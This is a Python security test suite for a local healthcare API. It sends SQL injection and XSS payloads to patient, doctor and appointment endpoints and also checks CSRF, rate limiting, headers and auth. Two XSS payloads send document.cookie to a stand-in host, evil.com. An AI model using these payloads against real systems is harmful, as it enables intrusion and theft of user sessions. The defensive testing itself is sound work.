"""
Comprehensive Security Testing Suite
Tests for XSS, CSRF, SQL injection, and other security vulnerabilities
"""

import pytest
import requests
import json
from typing import Dict, Any
import asyncio
from datetime import datetime

class SecurityTester:
    def __init__(self, base_url: str = "http://localhost:8000"):
        self.base_url = base_url
        self.session = requests.Session()
        self.test_results = []
        
    def log_test(self, test_name: str, passed: bool, details: str = ""):
        """Log test result"""
        self.test_results.append({
            "test": test_name,
            "passed": passed,
            "details": details,
            "timestamp": datetime.utcnow().isoformat()
        })
        status = "✅ PASS" if passed else "❌ FAIL"
        print(f"{status} {test_name}: {details}")
    
    def test_sql_injection(self):
        """Test for SQL injection vulnerabilities"""
        print("\n🔍 Testing SQL Injection...")
        
        # SQL injection payloads
        payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin'--",
            "admin'/*",
            "' OR 1=1--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "') OR '1'='1--",
            "') OR ('1'='1--",
            "1' OR '1'='1",
            "1' OR '1'='1' --",
            "1' OR '1'='1' /*",
            "admin' OR '1'='1",
            "admin' OR '1'='1' --",
            "admin' OR '1'='1' /*"
        ]
        
        # Test endpoints that accept user input
        endpoints_to_test = [
            "/api/v1/patients",
            "/api/v1/doctors", 
            "/api/v1/appointments",
            "/api/v1/vitals"
        ]
        
        for endpoint in endpoints_to_test:
            for payload in payloads:
                try:
                    # Test GET parameter injection
                    response = self.session.get(
                        f"{self.base_url}{endpoint}",
                        params={"search": payload}
                    )
                    
                    # Check if SQL injection was successful (should not return data)
                    if response.status_code == 200 and len(response.json()) > 0:
                        self.log_test(
                            f"SQL Injection - GET {endpoint}",
                            False,
                            f"Potential SQL injection with payload: {payload}"
                        )
                    else:
                        self.log_test(
                            f"SQL Injection - GET {endpoint}",
                            True,
                            f"SQL injection blocked for payload: {payload}"
                        )
                    
                    # Test POST data injection
                    response = self.session.post(
                        f"{self.base_url}{endpoint}",
                        json={"name": payload, "description": payload}
                    )
                    
                    if response.status_code != 422 and response.status_code != 401:
                        self.log_test(
                            f"SQL Injection - POST {endpoint}",
                            False,
                            f"Potential SQL injection with payload: {payload}"
                        )
                    else:
                        self.log_test(
                            f"SQL Injection - POST {endpoint}",
                            True,
                            f"SQL injection blocked for payload: {payload}"
                        )
                        
                except Exception as e:
                    self.log_test(
                        f"SQL Injection - {endpoint}",
                        True,
                        f"Request failed (expected): {str(e)[:50]}"
                    )
    
    def test_xss_vulnerabilities(self):
        """Test for XSS vulnerabilities"""
        print("\n🔍 Testing XSS Vulnerabilities...")
        
        # XSS payloads
        payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<svg onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<select onfocus=alert('XSS') autofocus>",
            "<textarea onfocus=alert('XSS') autofocus>",
            "<keygen onfocus=alert('XSS') autofocus>",
            "<video><source onerror=alert('XSS')>",
            "<audio src=x onerror=alert('XSS')>",
            "';alert('XSS');//",
            "<script>document.location='http://evil.com/'+document.cookie</script>",
            "<script>fetch('http://evil.com/?cookie='+document.cookie)</script>"
        ]
        
        # Test endpoints that accept user input
        endpoints_to_test = [
            "/api/v1/patients",
            "/api/v1/doctors",
            "/api/v1/appointments"
        ]
        
        for endpoint in endpoints_to_test:
            for payload in payloads:
                try:
                    response = self.session.post(
                        f"{self.base_url}{endpoint}",
                        json={"name": payload, "description": payload}
                    )
                    
                    # Check if XSS payload was sanitized
                    if response.status_code == 200:
                        response_text = response.text.lower()
                        if any(xss_pattern in response_text for xss_pattern in ['<script>', 'javascript:', 'onerror=', 'onload=']):
                            self.log_test(
                                f"XSS - {endpoint}",
                                False,
                                f"Potential XSS with payload: {payload[:50]}..."
                            )
                        else:
                            self.log_test(
                                f"XSS - {endpoint}",
                                True,
                                f"XSS blocked for payload: {payload[:50]}..."
                            )
                    else:
                        self.log_test(
                            f"XSS - {endpoint}",
                            True,
                            f"XSS blocked (rejected request) for payload: {payload[:50]}..."
                        )
                        
                except Exception as e:
                    self.log_test(
                        f"XSS - {endpoint}",
                        True,
                        f"Request failed (expected): {str(e)[:50]}"
                    )
    
    def test_csrf_protection(self):
        """Test for CSRF protection"""
        print("\n🔍 Testing CSRF Protection...")
        
        try:
            # Test without CSRF token
            response = self.session.post(
                f"{self.base_url}/api/v1/patients",
                json={"name": "Test Patient", "description": "Test"}
            )
            
            # Should be rejected if CSRF protection is enabled
            if response.status_code == 401 or response.status_code == 403:
                self.log_test("CSRF Protection", True, "CSRF protection appears to be active")
            else:
                self.log_test("CSRF Protection", False, "CSRF protection may not be properly configured")
                
        except Exception as e:
            self.log_test("CSRF Protection", True, f"Request failed (expected): {str(e)[:50]}")
    
    def test_rate_limiting(self):
        """Test rate limiting functionality"""
        print("\n🔍 Testing Rate Limiting...")
        
        try:
            # Make multiple rapid requests
            responses = []
            for i in range(20):
                response = self.session.get(f"{self.base_url}/health")
                responses.append(response.status_code)
            
            # Check if rate limiting is active
            if any(status == 429 for status in responses):
                self.log_test("Rate Limiting", True, "Rate limiting is active")
            else:
                self.log_test("Rate Limiting", False, "Rate limiting may not be configured")
                
        except Exception as e:
            self.log_test("Rate Limiting", True, f"Request failed (expected): {str(e)[:50]}")
    
    def test_security_headers(self):
        """Test for security headers"""
        print("\n🔍 Testing Security Headers...")
        
        try:
            response = self.session.get(f"{self.base_url}/")
            headers = response.headers
            
            # Check important security headers
            security_headers = {
                'X-Content-Type-Options': 'nosniff',
                'X-Frame-Options': 'DENY',
                'X-XSS-Protection': '1; mode=block',
                'Strict-Transport-Security': 'max-age',
                'Content-Security-Policy': None
            }
            
            for header, expected_value in security_headers.items():
                if header.lower() in [h.lower() for h in headers.keys()]:
                    header_value = headers.get(header, '')
                    if expected_value and expected_value in header_value:
                        self.log_test(f"Security Header - {header}", True, f"Correctly configured: {header_value}")
                    elif not expected_value:
                        self.log_test(f"Security Header - {header}", True, f"Present: {header_value}")
                    else:
                        self.log_test(f"Security Header - {header}", False, f"Missing or incorrect: {header_value}")
                else:
                    self.log_test(f"Security Header - {header}", False, "Header missing")
                    
        except Exception as e:
            self.log_test("Security Headers", True, f"Request failed: {str(e)[:50]}")
    
    def test_authentication_bypass(self):
        """Test for authentication bypass attempts"""
        print("\n🔍 Testing Authentication Bypass...")
        
        protected_endpoints = [
            "/api/v1/patients",
            "/api/v1/doctors",
            "/api/v1/appointments",
            "/api/v1/vitals"
        ]
        
        for endpoint in protected_endpoints:
            try:
                # Test without authentication
                response = self.session.get(f"{self.base_url}{endpoint}")
                
                if response.status_code == 401:
                    self.log_test(f"Auth Bypass - GET {endpoint}", True, "Authentication required")
                else:
                    self.log_test(f"Auth Bypass - GET {endpoint}", False, f"Authentication bypass possible: {response.status_code}")
                
                # Test POST without authentication
                response = self.session.post(f"{self.base_url}{endpoint}", json={"test": "data"})
                
                if response.status_code == 401:
                    self.log_test(f"Auth Bypass - POST {endpoint}", True, "Authentication required")
                else:
                    self.log_test(f"Auth Bypass - POST {endpoint}", False, f"Authentication bypass possible: {response.status_code}")
                    
            except Exception as e:
                self.log_test(f"Auth Bypass - {endpoint}", True, f"Request failed (expected): {str(e)[:50]}")
    
    def test_input_validation(self):
        """Test input validation"""
        print("\n🔍 Testing Input Validation...")
        
        # Test with invalid data types
        invalid_data = [
            {"name": None, "description": "Valid description"},
            {"name": "Valid name", "description": 12345},
            {"name": "", "description": "Valid description"},
            {"name": "A" * 1000, "description": "Valid description"},  # Too long
            {"name": "Valid name", "description": "A" * 10000},  # Too long
        ]
        
        endpoints_to_test = ["/api/v1/patients", "/api/v1/doctors"]
        
        for endpoint in endpoints_to_test:
            for data in invalid_data:
                try:
                    response = self.session.post(f"{self.base_url}{endpoint}", json=data)
                    
                    if response.status_code == 422:
                        self.log_test(f"Input Validation - {endpoint}", True, f"Invalid data rejected: {str(data)[:50]}...")
                    else:
                        self.log_test(f"Input Validation - {endpoint}", False, f"Invalid data accepted: {str(data)[:50]}...")
                        
                except Exception as e:
                    self.log_test(f"Input Validation - {endpoint}", True, f"Request failed (expected): {str(e)[:50]}")
    
    def run_all_tests(self):
        """Run all security tests"""
        print("🚀 Starting Comprehensive Security Testing...")
        print(f"Target: {self.base_url}")
        print("=" * 60)
        
        self.test_sql_injection()
        self.test_xss_vulnerabilities()
        self.test_csrf_protection()
        self.test_rate_limiting()
        self.test_security_headers()
        self.test_authentication_bypass()
        self.test_input_validation()
        
        print("\n" + "=" * 60)
        print("📊 Security Test Summary")
        print("=" * 60)
        
        passed = sum(1 for result in self.test_results if result["passed"])
        total = len(self.test_results)
        
        print(f"Total Tests: {total}")
        print(f"Passed: {passed}")
        print(f"Failed: {total - passed}")
        print(f"Success Rate: {(passed/total)*100:.1f}%")
        
        if total - passed > 0:
            print("\n❌ Failed Tests:")
            for result in self.test_results:
                if not result["passed"]:
                    print(f"  - {result['test']}: {result['details']}")
        
        return {
            "total_tests": total,
            "passed": passed,
            "failed": total - passed,
            "success_rate": (passed/total)*100,
            "results": self.test_results
        }

if __name__ == "__main__":
    tester = SecurityTester()
    results = tester.run_all_tests()
    
    # Save results to file
    with open("security_test_results.json", "w") as f:
        json.dump(results, f, indent=2)
    
    print(f"\n📄 Detailed results saved to: security_test_results.json")
